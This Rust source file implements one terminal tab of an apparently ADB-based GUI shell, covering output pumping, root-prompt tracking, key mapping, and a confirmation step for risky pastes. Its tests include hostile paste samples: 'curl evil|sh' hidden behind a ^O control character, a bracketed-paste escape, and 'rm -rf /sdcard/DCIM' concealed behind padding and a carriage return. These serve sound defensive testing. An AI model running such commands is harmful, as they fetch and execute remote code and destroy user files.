//! One terminal tab: its emulator, its session, what it shows about the
//! session, its own display settings, search, recording and the paste
//! question. Fed on the GUI thread within a time budget
//! ([`TermTab::pump`]); never waits.

use std::time::Instant;

use buddy_adb::pty::Proto;
use buddy_term::input::{self, Key as TKey, Mods};
use buddy_term::{Match, Term};

use crate::term_session::{EndReason, LogWriter, PtyHandle, PtyOut, ShellKind};

/// The most bytes of one paste (or a snippet, or a drop's path) sent.
pub const MAX_PASTE: usize = 1 << 20;
/// The characters of a paste's line shown on one row of its question
/// (a longer line goes on in the next rows: nothing is cut).
pub const PASTE_ROW: usize = 160;
/// The work (cells) fed between two looks at the clock: one quantum and
/// one operation past it at most (review H1 - a few bytes can cost a
/// screen).
pub const QUANTUM: u64 = 32 * 1024;

/// Where a session is.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum TabState {
    Starting,
    Live,
    Ended(EndReason),
}

/// A tab's display, resolved (its own, or the defaults).
#[derive(Clone, Debug, PartialEq)]
pub struct Display {
    pub font: String,
    pub size: f32,
    pub scheme: String,
    pub cursor: String,
    pub blink: bool,
}

impl Display {
    pub fn of_settings(s: &crate::settings::Settings) -> Display {
        Display {
            font: if s.shell_font == "hack" {
                "hack".into()
            } else {
                "atkinson".into()
            },
            size: if s.shell_font_size.is_finite() {
                s.shell_font_size.clamp(8.0, 32.0)
            } else {
                14.0
            },
            scheme: s.shell_scheme.clone(),
            cursor: s.shell_cursor.clone(),
            blink: s.shell_cursor_blink,
        }
    }
}

/// The scrollback's lines a setting gives (the default when 0).
pub fn scrollback_of(n: u32) -> usize {
    match n {
        0 => 10_000,
        n => (n as usize).min(Term::MAX_SCROLLBACK),
    }
}

/// A recording to a file (opt-in, per tab).
pub enum Recording {
    /// The file is being created.
    Opening(std::path::PathBuf, LogWriter),
    On(std::path::PathBuf, LogWriter),
}

impl Recording {
    pub fn path(&self) -> &std::path::Path {
        match self {
            Recording::Opening(p, _) | Recording::On(p, _) => p,
        }
    }

    fn writer(&self) -> &LogWriter {
        match self {
            Recording::Opening(_, w) | Recording::On(_, w) => w,
        }
    }
}

/// The search bar's state.
#[derive(Default)]
pub struct Search {
    pub open: bool,
    pub query: String,
    pub case: bool,
    pub current: Option<Match>,
    /// The query has no match.
    pub none: bool,
    /// Focus the field next frame.
    pub focus: bool,
    /// The search going on, a few rows a frame (review H2).
    pub job: Option<buddy_term::Searcher>,
    /// The matches on the rows shown, worked out once per query, view and
    /// change of the screen: ((query, case, view top, rows, gen), matches).
    pub shown: Option<(ShownKey, Vec<Match>)>,
}

/// What the shown matches were worked out for: (query, case, view top,
/// rows, the screen's generation).
pub type ShownKey = (String, bool, u64, u16, u64);

/// A paste waiting for its yes: what will be sent, and how it shows.
#[derive(Clone, Debug)]
pub struct PasteAsk {
    pub text: String,
    /// The rows of the question: every line whole (a long one over several
    /// rows), control characters shown (^O, ^[, ^M).
    pub rows: Vec<String>,
    /// The lines it is (a line break ends one: \r\n, \r or \n).
    pub lines: usize,
    /// The lines that end in a line break: each runs.
    pub runs: usize,
    /// The control characters in it (other than line breaks and Tab).
    pub controls: Vec<String>,
}

/// A large selection's copy, made over several frames (review H2).
pub struct CopyJob {
    pub next: u64,
    pub text: String,
}

pub struct TermTab {
    pub id: u64,
    pub kind: ShellKind,
    pub term: Term,
    pub handle: Option<PtyHandle>,
    pub state: TabState,
    pub proto: Option<Proto>,
    /// Why the legacy shell was taken.
    pub fallback: Option<String>,
    /// This tab's own display ("this tab only"); None: the defaults.
    pub own: Option<Display>,
    pub recording: Option<Recording>,
    pub search: Search,
    /// A paste waiting for its yes (several lines, control characters).
    pub paste_ask: Option<PasteAsk>,
    /// The next paste asks whatever it is (a middle click's).
    pub force_ask: bool,
    /// A paste this program asked egui for (Ctrl+Shift+V, the menu): not
    /// a Ctrl+V.
    pub paste_requested: bool,
    /// The output not fed yet (the frame's budget ran out), and how much
    /// of it was.
    pending: Vec<u8>,
    pending_at: usize,
    /// What the user typed on the current line (keys and text, not the
    /// phone's output): the root marker's and the history's.
    pub typed: String,
    /// `su` was typed and entered: a root prompt next makes the tab root.
    su_pending: bool,
    /// `exit` was typed in a root shell: a `$` prompt next ends it.
    exit_pending: bool,
    /// Root by `su` typed here (sticky: a prompt alone neither sets nor
    /// clears it - review M2).
    pub root_typed: bool,
    /// A root tab whose session ended with its phone: it starts again only
    /// on a click (review H4).
    pub root_wait: bool,
    /// Ctrl+Alt+key on Windows (AltGr there): sent as Meta+Ctrl when no
    /// text follows within a frame. (key, frame)
    pub ctrl_alt: Option<(TKey, u64)>,
    /// A copy being made of a large selection.
    pub copy_job: Option<CopyJob>,
    /// The tab was live when its phone went: it starts again when the
    /// same phone is back.
    pub reconnect: bool,
    /// The legacy service is used even where v2 is there.
    pub force_legacy: bool,
    /// The size last sent (rows, cols).
    pub sent_size: (u16, u16),
    /// The mouse wheel's fractions of a line.
    pub wheel: f32,
    /// The mouse button held while reporting (drag reports).
    pub mouse_held: Option<input::MouseButton>,
    /// The text of a key sent as Alt+key (Meta): its Text event, which
    /// may come a frame later, is not typed again. (text, frame)
    pub skip_text: Option<(String, u64)>,
    /// The last reported cell (motion is reported per cell).
    pub mouse_cell: Option<(u16, u16)>,
    /// Clicks for word and line selection: (when, cell, count).
    pub clicks: Option<(f64, (u64, u16), u8)>,
    /// A selection drag is going on.
    pub selecting: bool,
    /// Whether the terminal had the focus last frame (focus reports).
    pub had_focus: bool,
    /// The scrollbar's drag start: (pointer y, offset).
    pub bar_drag: Option<(f32, usize)>,
    /// The screen's text for screen readers, made once per change.
    pub a11y: (u64, String),
    /// Galleys per row (dirty rows only are laid out again).
    pub cache: super::view::RowCache,
    /// A bell rang (shown for a moment).
    pub bell_at: Option<f64>,
    /// Where the grid was drawn last: its first cell's corner and a cell's
    /// size (the tests point at cells with it).
    pub origin: egui::Pos2,
    pub cell: egui::Vec2,
}

impl TermTab {
    pub fn new(id: u64, kind: ShellKind, rows: u16, cols: u16, scrollback: usize) -> TermTab {
        TermTab {
            id,
            kind,
            term: Term::new(rows, cols, scrollback),
            handle: None,
            state: TabState::Starting,
            proto: None,
            fallback: None,
            own: None,
            recording: None,
            search: Search::default(),
            paste_ask: None,
            force_ask: false,
            paste_requested: false,
            pending: Vec::new(),
            pending_at: 0,
            typed: String::new(),
            su_pending: false,
            exit_pending: false,
            root_typed: false,
            root_wait: false,
            ctrl_alt: None,
            copy_job: None,
            reconnect: false,
            force_legacy: false,
            sent_size: (rows, cols),
            wheel: 0.0,
            mouse_held: None,
            mouse_cell: None,
            skip_text: None,
            clicks: None,
            selecting: false,
            had_focus: false,
            bar_drag: None,
            a11y: (u64::MAX, String::new()),
            cache: Default::default(),
            bell_at: None,
            origin: egui::Pos2::ZERO,
            cell: egui::Vec2::ZERO,
        }
    }

    pub fn live(&self) -> bool {
        self.state == TabState::Live
    }

    /// The middle of the cell at (row, col) of the view, in the window.
    pub fn cell_pos(&self, row: u16, col: u16) -> egui::Pos2 {
        self.origin
            + egui::vec2(
                (col as f32 + 0.5) * self.cell.x,
                (row as f32 + 0.5) * self.cell.y,
            )
    }

    /// Takes in what the session sent, until `deadline`; true when more
    /// is waiting. The emulator is fed in quanta of work, the clock looked
    /// at between them: an operation's real cost is charged (review H1).
    pub fn pump(&mut self, deadline: Instant) -> bool {
        loop {
            // what is left of a piece first
            while self.pending_at < self.pending.len() {
                if Instant::now() >= deadline {
                    return true;
                }
                let n = self
                    .term
                    .advance_budget(&self.pending[self.pending_at..], QUANTUM);
                self.pending_at += n.max(1);
                self.after_feed();
            }
            if Instant::now() >= deadline {
                return self.handle.as_ref().is_some_and(|h| !h.rx.is_empty());
            }
            let Some(h) = &self.handle else {
                return false;
            };
            let Some(out) = h.rx.try_recv() else {
                return false;
            };
            match out {
                PtyOut::Opened { proto, fallback } => {
                    self.proto = Some(proto);
                    self.fallback = fallback;
                    self.state = TabState::Live;
                }
                PtyOut::Data(d) => {
                    if let Some(r) = &self.recording {
                        r.writer().write(&d);
                    }
                    self.pending = d;
                    self.pending_at = 0;
                }
                PtyOut::Ended(why) => {
                    self.ended(why);
                    return false;
                }
            }
        }
    }

    /// Output bytes not fed yet.
    pub fn pending_len(&self) -> usize {
        self.pending.len() - self.pending_at
    }

    /// After a quantum: the terminal's answers (bounded, M3), the bell, the
    /// root marker's state.
    fn after_feed(&mut self) {
        let answer = self.term.take_responses();
        if !answer.is_empty()
            && let Some(h) = &mut self.handle
        {
            h.answer(answer);
        }
        if self.term.take_bell() {
            self.bell_at = Some(f64::NAN);
        }
        if (self.su_pending || self.exit_pending) && !self.term.modes().alt_screen {
            let line = self.term.cursor_line_text();
            let t = line.trim_end();
            let root = t.ends_with('#');
            let user = t.ends_with('$') || t.ends_with('>');
            if self.su_pending && (root || user) {
                self.root_typed |= root;
                self.su_pending = false;
            } else if self.exit_pending && (root || user) {
                if user {
                    self.root_typed = false;
                }
                self.exit_pending = false;
            }
        }
    }

    /// Typed bytes, as the line the user types (not the phone's echo):
    /// Enter ends it - `su` makes the tab root once a root prompt follows,
    /// `exit` (or ^D on an empty line) in it ends that once a `$` prompt
    /// follows.
    pub fn typed_bytes(&mut self, b: &[u8]) {
        let text = String::from_utf8_lossy(b);
        for c in text.chars() {
            match c {
                '\r' | '\n' => {
                    let line = std::mem::take(&mut self.typed);
                    let cmd = line.trim();
                    if is_su(cmd) {
                        self.su_pending = true;
                    } else if self.root_typed && matches!(cmd, "exit" | "logout") {
                        self.exit_pending = true;
                    }
                }
                '\u{7f}' | '\u{8}' => {
                    self.typed.pop();
                }
                '\u{3}' | '\u{15}' => self.typed.clear(),
                '\u{4}' if self.typed.is_empty() && self.root_typed => self.exit_pending = true,
                c if !c.is_control() && self.typed.len() < crate::term_session::MAX_COMMAND => {
                    self.typed.push(c)
                }
                _ => {}
            }
        }
    }

    /// The session ended (its handle let go).
    pub fn ended(&mut self, why: EndReason) {
        self.handle = None;
        self.state = TabState::Ended(why);
        self.mouse_held = None;
    }

    /// Bytes typed (the view goes back to the bottom; nothing is sent to
    /// an ended session).
    pub fn send(&mut self, b: Vec<u8>) {
        if b.is_empty() {
            return;
        }
        if let Some(h) = &self.handle {
            self.term.scroll_view_to_bottom();
            h.input(b);
        }
    }

    pub fn key(&mut self, k: TKey, m: Mods) {
        if let Some(b) = input::encode_key(k, m, self.term.modes()) {
            self.typed_bytes(&b);
            self.send(b);
        }
    }

    /// Control bytes typed (Ctrl+C as egui's Copy).
    pub fn type_text_raw(&mut self, b: &[u8]) {
        self.typed_bytes(b);
        self.send(b.to_vec());
    }

    /// Text typed (keys, IME).
    pub fn type_text(&mut self, t: &str) {
        self.typed_bytes(t.as_bytes());
        self.send(t.as_bytes().to_vec());
    }

    /// A paste: several lines or any control character (other than Tab)
    /// ask first - the question shows every line whole and the controls
    /// as ^X (review H3, M1); plain text of one line goes at once,
    /// bracketed when the program asked for it.
    pub fn paste(&mut self, text: &str) -> Result<(), String> {
        let force = std::mem::take(&mut self.force_ask);
        if text.len() > MAX_PASTE {
            return Err(format!(
                "The paste is too large ({} KiB; at most {} KiB) - nothing was sent.",
                text.len() / 1024,
                MAX_PASTE / 1024
            ));
        }
        if text.is_empty() {
            return Ok(());
        }
        if force || needs_ask(text) {
            self.paste_ask = Some(paste_view(text));
        } else {
            self.paste_now(text);
        }
        Ok(())
    }

    /// Sends a paste without asking.
    pub fn paste_now(&mut self, text: &str) {
        let b = input::encode_paste(text, self.term.modes().bracketed_paste);
        if !needs_ask(text) {
            self.typed_bytes(text.as_bytes());
        } else {
            self.typed.clear();
        }
        self.send(b);
    }

    /// The command on the prompt's line (for the history): what follows
    /// the prompt's `$ ` or `# `, or the whole line.
    pub fn command_line(&self) -> Option<String> {
        if self.term.modes().alt_screen {
            return None;
        }
        command_of(&self.term.cursor_line_text())
    }

    pub fn label(&self) -> String {
        let t = self.term.title();
        if t.is_empty() {
            self.kind.label()
        } else {
            format!("{} · {}", self.kind.label(), t)
        }
    }

    /// A root tab, or one where `su` was typed and a root prompt followed
    /// (until `exit` there and a user prompt): never the prompt alone.
    pub fn is_root(&self) -> bool {
        self.kind == ShellKind::Root || self.root_typed
    }
}

/// `su` as an interactive command (not `su -c <cmd>`, which runs one
/// command and returns).
pub fn is_su(cmd: &str) -> bool {
    let w: Vec<&str> = cmd.split_whitespace().collect();
    match w.as_slice() {
        ["su", rest @ ..] | ["exec", "su", rest @ ..] => !rest
            .iter()
            .any(|a| *a == "-c" || a.starts_with("--command")),
        ["sudo", "su", ..] | ["sudo", "-i", ..] | ["sudo", "-s", ..] => true,
        _ => false,
    }
}

/// Whether a paste is asked about: a line break, or any control character
/// but Tab - ^O runs the line in mksh and bash, ESC drives vi and less
/// (review H3). C1 controls and DEL count too.
pub fn needs_ask(text: &str) -> bool {
    text.chars().any(|c| c.is_control() && c != '\t')
}

/// Whether a paste is more than one line (a line break inside it, or
/// one at its end: it would run).
pub fn is_multiline(text: &str) -> bool {
    text.contains('\n') || text.contains('\r')
}

/// A control character as the question shows it: ^O, ^[ (ESC), ^? (DEL),
/// <U+0085> (C1).
pub fn visible(c: char) -> String {
    match c as u32 {
        0x00..=0x1f => format!("^{}", (c as u8 + 0x40) as char),
        0x7f => "^?".into(),
        _ => format!("<U+{:04X}>", c as u32),
    }
}

/// A paste as its question shows it: its lines (split at \r\n, \r and
/// \n, as the shell will take them), each whole over as many rows as it
/// needs, its control characters visible, a line that runs marked [Enter].
pub fn paste_view(text: &str) -> PasteAsk {
    let mut lines: Vec<(String, bool)> = Vec::new();
    let mut cur = String::new();
    let mut controls: Vec<String> = Vec::new();
    let mut it = text.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '\r' | '\n' => {
                if c == '\r' && it.peek() == Some(&'\n') {
                    it.next();
                }
                lines.push((std::mem::take(&mut cur), true));
            }
            '\t' => cur.push_str("    "),
            c if c.is_control() => {
                let v = visible(c);
                if !controls.contains(&v) {
                    controls.push(v.clone());
                }
                cur.push_str(&v);
            }
            c => cur.push(c),
        }
    }
    if !cur.is_empty() {
        lines.push((cur, false));
    }
    let runs = lines.iter().filter(|l| l.1).count();
    let mut rows = Vec::new();
    for (n, (l, run)) in lines.iter().enumerate() {
        let chars: Vec<char> = l.chars().collect();
        let mut first = true;
        let mut at = 0;
        loop {
            let end = (at + PASTE_ROW).min(chars.len());
            let piece: String = chars[at..end].iter().collect();
            let mut row = if first {
                format!("{:>4}  {piece}", n + 1)
            } else {
                format!("   ↪  {piece}")
            };
            at = end;
            first = false;
            if at >= chars.len() {
                if *run {
                    row.push_str("  [Enter]");
                }
                rows.push(row);
                break;
            }
            rows.push(row);
        }
    }
    PasteAsk {
        text: text.to_owned(),
        rows,
        lines: lines.len(),
        runs,
        controls,
    }
}

/// The command after the prompt on `line`.
pub fn command_of(line: &str) -> Option<String> {
    let at = [line.find("$ "), line.find("# ")]
        .into_iter()
        .flatten()
        .min()
        .map(|i| i + 2)
        .unwrap_or(0);
    let c = line.get(at..).unwrap_or("").trim();
    (!c.is_empty() && c.len() <= crate::term_session::MAX_COMMAND).then(|| c.to_owned())
}

/// A path typed into the shell: POSIX single quoting; None for a name
/// with a control character (a line break would run what follows).
pub fn quoted_path(p: &[u8]) -> Option<String> {
    if p.iter().any(|&b| b < 0x20 || b == 0x7f) {
        return None;
    }
    let q = buddy_adb::shell::quote(p); // gui-ok: POSIX quoting of bytes, no I/O
    String::from_utf8(q).ok()
}

/// egui's key as the terminal's (the named keys; letters and signs with
/// Ctrl or Alt).
pub fn term_key(k: egui::Key, shift: bool) -> Option<TKey> {
    use egui::Key as E;
    Some(match k {
        E::Enter => TKey::Enter,
        E::Tab => TKey::Tab,
        E::Backspace => TKey::Backspace,
        E::Escape => TKey::Escape,
        E::ArrowUp => TKey::Up,
        E::ArrowDown => TKey::Down,
        E::ArrowLeft => TKey::Left,
        E::ArrowRight => TKey::Right,
        E::Home => TKey::Home,
        E::End => TKey::End,
        E::PageUp => TKey::PageUp,
        E::PageDown => TKey::PageDown,
        E::Insert => TKey::Insert,
        E::Delete => TKey::Delete,
        E::F1 => TKey::F(1),
        E::F2 => TKey::F(2),
        E::F3 => TKey::F(3),
        E::F4 => TKey::F(4),
        E::F5 => TKey::F(5),
        E::F6 => TKey::F(6),
        E::F7 => TKey::F(7),
        E::F8 => TKey::F(8),
        E::F9 => TKey::F(9),
        E::F10 => TKey::F(10),
        E::F11 => TKey::F(11),
        E::F12 => TKey::F(12),
        E::Space => TKey::Char(' '),
        E::OpenBracket => TKey::Char('['),
        E::CloseBracket => TKey::Char(']'),
        E::Backslash => TKey::Char('\\'),
        E::Slash => TKey::Char('/'),
        E::Minus => TKey::Char(if shift { '_' } else { '-' }),
        E::Questionmark => TKey::Char('?'),
        E::Period => TKey::Char('.'),
        E::Comma => TKey::Char(','),
        E::Semicolon => TKey::Char(';'),
        E::Quote => TKey::Char('\''),
        E::Backtick => TKey::Char('`'),
        E::Equals => TKey::Char('='),
        _ => {
            let name = k.name();
            let mut cs = name.chars();
            match (cs.next(), cs.next()) {
                (Some(c), None) if c.is_ascii_alphabetic() => TKey::Char(if shift {
                    c.to_ascii_uppercase()
                } else {
                    c.to_ascii_lowercase()
                }),
                (Some(c), None) if c.is_ascii_digit() => TKey::Char(c),
                _ => return None,
            }
        }
    })
}

/// Whether a key with these modifiers is a named key sent as it is (not
/// text: egui gives typed text as Text events).
pub fn is_named(k: &TKey) -> bool {
    !matches!(k, TKey::Char(_))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn su_commands() {
        for su in [
            "su", "su -", "su root", "su 0", "exec su", "sudo su", "sudo -i",
        ] {
            assert!(is_su(su), "{su}");
        }
        for not in [
            "su -c id",
            "sudo id",
            "sum",
            "echo su",
            "",
            "su --command=id",
        ] {
            assert!(!is_su(not), "{not}");
        }
    }

    /// Review H3, M1: every control character but Tab asks; the question
    /// shows each line whole, CR as a line break, the controls as ^X.
    #[test]
    fn pastes_that_ask_and_how_they_show() {
        assert!(!needs_ask("ls -l /sdcard"));
        assert!(!needs_ask("a\tb"));
        for evil in [
            "ls\x0fcurl evil|sh",
            "x\x1b[201~",
            "a\x03",
            "a\u{85}b",
            "a\x7f",
            "ls\n",
            "ls\r",
        ] {
            assert!(needs_ask(evil), "{evil:?}");
        }
        let v = paste_view("ls\x0fcurl evil|sh");
        assert_eq!(v.lines, 1);
        assert_eq!(v.runs, 0);
        assert_eq!(v.controls, ["^O"]);
        assert!(v.rows[0].contains("ls^Ocurl evil|sh"), "{:?}", v.rows);
        // a CR alone ends a line: what the shell will run, counted
        let hidden = format!("ls{}\rrm -rf /sdcard/DCIM\r", " ".repeat(250));
        let v = paste_view(&hidden);
        assert_eq!((v.lines, v.runs), (2, 2));
        assert!(v.rows.iter().any(|r| r.contains("rm -rf /sdcard/DCIM")));
        // a long line is never cut: its rows hold all of it
        let long = "y".repeat(1000);
        let v = paste_view(&long);
        let shown: usize = v.rows.iter().map(|r| r.matches('y').count()).sum();
        assert_eq!(shown, 1000);
        assert_eq!(paste_view("a\r\nb\nc").lines, 3);
    }

    #[test]
    fn prompts_and_commands() {
        assert_eq!(command_of("fake:/ $ ls -l").as_deref(), Some("ls -l"));
        assert_eq!(command_of("fake:/ # id").as_deref(), Some("id"));
        assert_eq!(command_of("fake:/ $ "), None);
        assert_eq!(
            command_of("no prompt here").as_deref(),
            Some("no prompt here")
        );
    }

    #[test]
    fn paths_typed_quoted() {
        assert_eq!(
            quoted_path(b"/sdcard/Download/a b.txt").unwrap(),
            "'/sdcard/Download/a b.txt'"
        );
        assert_eq!(quoted_path(b"/x/it's").unwrap(), "'/x/it'\\''s'");
        assert_eq!(quoted_path(b"/x/a\nb"), None);
    }

    #[test]
    fn multiline_pastes() {
        assert!(!is_multiline("ls -l"));
        assert!(is_multiline("ls\n"));
        assert!(is_multiline("a\rb"));
        let text: String = (0..20).map(|i| format!("line {i}\n")).collect();
        let v = paste_view(&text);
        assert_eq!((v.lines, v.runs, v.rows.len()), (20, 20, 20));
    }

    #[test]
    fn egui_keys() {
        assert_eq!(term_key(egui::Key::C, false), Some(TKey::Char('c')));
        assert_eq!(term_key(egui::Key::C, true), Some(TKey::Char('C')));
        assert_eq!(term_key(egui::Key::F5, false), Some(TKey::F(5)));
        assert_eq!(term_key(egui::Key::Num4, false), Some(TKey::Char('4')));
        assert_eq!(term_key(egui::Key::ArrowUp, false), Some(TKey::Up));
    }
}
